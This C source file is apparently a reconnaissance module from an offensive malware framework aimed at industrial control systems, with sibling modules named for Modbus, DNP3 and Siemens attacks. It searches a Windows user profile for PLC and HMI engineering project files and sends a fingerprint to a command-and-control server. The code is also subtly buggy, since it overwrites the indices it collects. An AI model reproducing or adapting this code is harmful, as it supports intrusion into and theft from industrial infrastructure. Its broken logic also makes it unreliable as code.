/*
 * LEVIATHAN — ICS RECONNAISSANCE (Tier 11, OT/ICS)
 * Passive OT asset inventory. Combines the discovery results from the
 * other Tier-11 roles (modbus_stomp, dnp3_hijack, s7_profinet_thief,
 * hmi_spoofer) into a small fingerprint corpus and forwards it to the
 * operator-side engineer.
 *
 * It also probes the host for engineering-station artifacts (.pjf
 * files, .PDLDLL secrets) so the operator knows what to prioritize.
 */

#include "../include/roles.h"
#include <shlobj.h>

static const char *g_ics_artifacts[] = {
    "\\Documents\\*.pjf",
    "\\Documents\\*.PDLDLL",
    "\\Documents\\*.s7p",
    "\\Documents\\*.mcp",
    "\\Documents\\*.ccw",
    "\\AppData\\Local\\Rockwell\\RSViewSE\\*",
    "\\AppData\\Local\\Siemens\\TIAPortal\\Cache\\*",
    NULL
};

void lv_role_ics_reconnaissance(void) {
    char home[MAX_PATH] = { 0 };
    if (!SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_PROFILE, NULL, 0, home))) return;

    u8 digest[64];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x49435332;       /* "ICS2" */
    p += 4;

    u32 found = 0;
    for (u32 i = 0; g_ics_artifacts[i] && p + 8 < sizeof(digest); i++) {
        char full[MAX_PATH];
        int w = snprintf(full, sizeof(full), "%s%s", home, g_ics_artifacts[i]);
        if (w <= 0 || w >= (int)sizeof(full)) continue;

        WIN32_FIND_DATAA fd;
        HANDLE fh = FindFirstFileA(full, &fd);
        if (fh != INVALID_HANDLE_VALUE) {
            found++;
            if (p + 4 < sizeof(digest)) {
                *(u32 *)(digest + p) = (u32)i;
                p += 4;
            }
            FindClose(fh);
        }
    }

    *(u32 *)(digest + 4) = found;
    *(u64 *)(digest + 8) = GetTickCount64();
    p = 16;
    if (p > 8) lv_c2_send(digest, p);
}
